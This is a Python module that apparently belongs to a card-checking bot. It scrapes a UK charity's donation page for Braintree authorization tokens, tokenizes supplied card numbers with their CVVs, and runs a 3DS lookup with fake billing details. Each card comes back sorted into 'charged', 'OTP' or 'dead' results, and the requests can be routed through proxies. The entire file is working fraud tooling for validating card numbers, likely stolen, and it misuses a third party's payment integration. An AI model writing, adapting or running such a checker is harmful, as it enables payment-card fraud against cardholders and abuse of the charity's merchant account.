"""Braintree 3DS2 lookup check (async port of the sample bot's bt_check)."""
import asyncio
import base64
import json
import random
import re
import time
from urllib.parse import urlparse

import aiohttp
from yarl import URL

from .shopify import outcome, UA

DONATE_URL = "https://cllsupport.org.uk/donate/"
MERCH_FALLBACK = "dyb5fmjx5t5wxckj"

STATUS_MAP = {
    "authenticate_successful": "Passed",
    "authenticate_attempt_successful": "Passed",
    "challenge_required": "OTP Required",
    "authenticate_frictionless_failed": "OTP Required",
    "lookup_card_error": "Error",
    "authenticate_rejected": "Declined",
    "lookup_error": "Error",
    "authenticate_unavailable": "Error",
    "authenticate_error": "Error",
    "no_response": "Failed",
}


def _result(status_text, detail, ms):
    if status_text == "Passed":
        return outcome("PASSED", detail, "braintree", 1.00, "USD", "Braintree 3DS2", ms, "charged")
    if status_text == "Declined":
        return outcome("DECLINED", detail, "braintree", 1.00, "USD", "Braintree 3DS2", ms, "dead")
    if status_text == "OTP Required":
        return outcome("OTP", detail, "braintree", 1.00, "USD", "Braintree 3DS2", ms, "dead")
    return outcome("ERROR", detail, "braintree", 1.00, "USD", "Braintree 3DS2", ms, "error")


async def check_braintree(card, proxy_url=None, timeout=40):
    t0 = time.time()
    cc, mes, ano, cvv = card["cc"], card["mes"], card["ano"], card["cvv"]
    proxy = proxy_url or None

    def finish(status_text, detail):
        return _result(status_text, detail, round((time.time() - t0), 2))

    try:
        conn = aiohttp.TCPConnector(ssl=False)
        jar = aiohttp.CookieJar(unsafe=True)
        async with aiohttp.ClientSession(connector=conn, cookie_jar=jar,
                                         timeout=aiohttp.ClientTimeout(total=timeout)) as s:
            jar.update_cookies({"cookie_test": "please_accept_for_session",
                                "civicAllowCookies": "yes"},
                               URL("https://cllsupport.org.uk/"))
            headers = {
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                "Accept-Language": "en-GB,en;q=0.9",
                "User-Agent": UA,
            }

            auth = merch = None
            for _ in range(3):
                try:
                    async with s.get(DONATE_URL, headers=headers, proxy=proxy) as r:
                        html = await r.text(errors="ignore")
                    m = (re.search(r'name="clientToken"\s+value="([^"]+)"', html)
                         or re.search(r'var\s+wc_braintree_client_token\s*=\s*\["(.*?)"\]', html))
                    if m:
                        try:
                            d = json.loads(base64.b64decode(m.group(1)).decode())
                            auth = d.get("authorizationFingerprint", "")
                            merch = d.get("merchantId", "")
                        except Exception:
                            auth = merch = None
                            raw = m.group(1)
                            # Some tokens are padded base64; retry with padding.
                            try:
                                pad = raw + "=" * (-len(raw) % 4)
                                d = json.loads(base64.b64decode(pad).decode())
                                auth = d.get("authorizationFingerprint", "")
                                merch = d.get("merchantId", "")
                            except Exception:
                                pass
                        if auth and merch:
                            break
                    if not auth:
                        a = re.search(r'"authorizationFingerprint"\s*:\s*"([^"]+)"', html)
                        mm = re.search(r'"merchantId"\s*:\s*"([^"]+)"', html)
                        if a:
                            auth = a.group(1)
                            merch = mm.group(1) if mm else MERCH_FALLBACK
                            break
                except Exception:
                    pass
                await asyncio.sleep(1)
            if not auth:
                return finish("Error", "Auth Failed")
            merch = merch or MERCH_FALLBACK

            # 1. tokenize card
            q = ("mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) "
                 "{ tokenizeCreditCard(input: $input) { token creditCard { bin brandCode last4 } } }")
            h = {"Authorization": f"Bearer {auth}", "Braintree-Version": "2018-05-10",
                 "Content-Type": "application/json"}
            body = {
                "clientSdkMetadata": {"source": "client", "integration": "custom",
                                      "sessionId": "00000000-0000-0000-0000-000000000000"},
                "query": q,
                "variables": {"input": {
                    "creditCard": {"number": cc, "expirationMonth": int(mes),
                                   "expirationYear": int(ano), "cvv": cvv},
                    "options": {"validate": False}}},
                "operationName": "TokenizeCreditCard",
            }
            try:
                async with s.post("https://payments.braintree-api.com/graphql", headers=h,
                                  json=body, proxy=proxy) as r:
                    d = await r.json(content_type=None)
            except Exception as e:
                return finish("Error", f"Token: {type(e).__name__}")
            if not isinstance(d, dict) or "errors" in d or not (d.get("data") or {}).get("tokenizeCreditCard"):
                return finish("Error", "Token Failed")
            tok = d["data"]["tokenizeCreditCard"].get("token")
            if not tok:
                return finish("Error", "Token Failed")

            # 2. 3DS lookup
            url = (f"https://api.braintreegateway.com/merchants/{merch}/client_api/v1/"
                   f"payment_methods/{tok}/three_d_secure/lookup")
            payload = {
                "amount": "1.00", "browserColorDepth": 24, "browserJavaEnabled": False,
                "browserJavascriptEnabled": True, "browserLanguage": "en-GB",
                "browserScreenHeight": 800, "browserScreenWidth": 360,
                "browserTimeZone": -345, "deviceChannel": "Browser",
                "additionalInfo": {
                    "ipAddress": "8.8.8.8", "billingLine1": "New York",
                    "billingCity": "New York", "billingState": "NY",
                    "billingPostalCode": "10080", "billingCountryCode": "US",
                    "billingPhoneNumber": "998773772", "billingGivenName": "diwas",
                    "billingSurname": "Py", "email": "diwasPy@gmail.com"},
                "bin": cc[:6],
                "dfReferenceId": f"0_{random.randint(1000, 9999)}-0000-0000-0000-000000000000",
                "clientMetadata": {
                    "requestedThreeDSecureVersion": "2", "sdkVersion": "web/3.115.1",
                    "cardinalDeviceDataCollectionTimeElapsed": random.randint(400, 2000),
                    "issuerDeviceDataCollectionTimeElapsed": random.randint(800, 5000),
                    "issuerDeviceDataCollectionResult": True},
                "authorizationFingerprint": auth,
                "braintreeLibraryVersion": "braintree/web/3.115.1",
                "_meta": {"merchantAppId": urlparse(DONATE_URL).netloc, "platform": "web",
                          "sdkVersion": "3.115.1", "source": "client",
                          "integration": "custom", "integrationType": "custom",
                          "sessionId": "00000000-0000-0000-0000-000000000000"},
            }
            try:
                async with s.post(url, headers={"Content-Type": "application/json"},
                                  json=payload, proxy=proxy) as r:
                    lk = await r.json(content_type=None) if r.status in (200, 201) else {}
            except Exception as e:
                return finish("Error", f"Lookup: {type(e).__name__}")

            cd = "no_response"
            en = "UNKNOWN"
            try:
                tds = lk["paymentMethod"]["threeDSecureInfo"]
                cd = tds.get("status") or "no_response"
                er = tds.get("enrolled")
                en = {"Y": "ENROLLED", "N": "NOT_ENROLLED", "U": "UNKNOWN"}.get(er, "UNKNOWN")
            except Exception:
                blob = json.dumps(lk)
                for key in STATUS_MAP:
                    if key in blob:
                        cd = key
                        break
            stt = STATUS_MAP.get(cd, "Unknown")
            elapsed = round(time.time() - t0, 2)
            return finish(stt, f"{stt} | {en} | {cd} ({elapsed}s)")
    except asyncio.TimeoutError:
        return finish("Error", "Timeout")
    except Exception as e:
        return finish("Error", f"{type(e).__name__}: {e}"[:100])
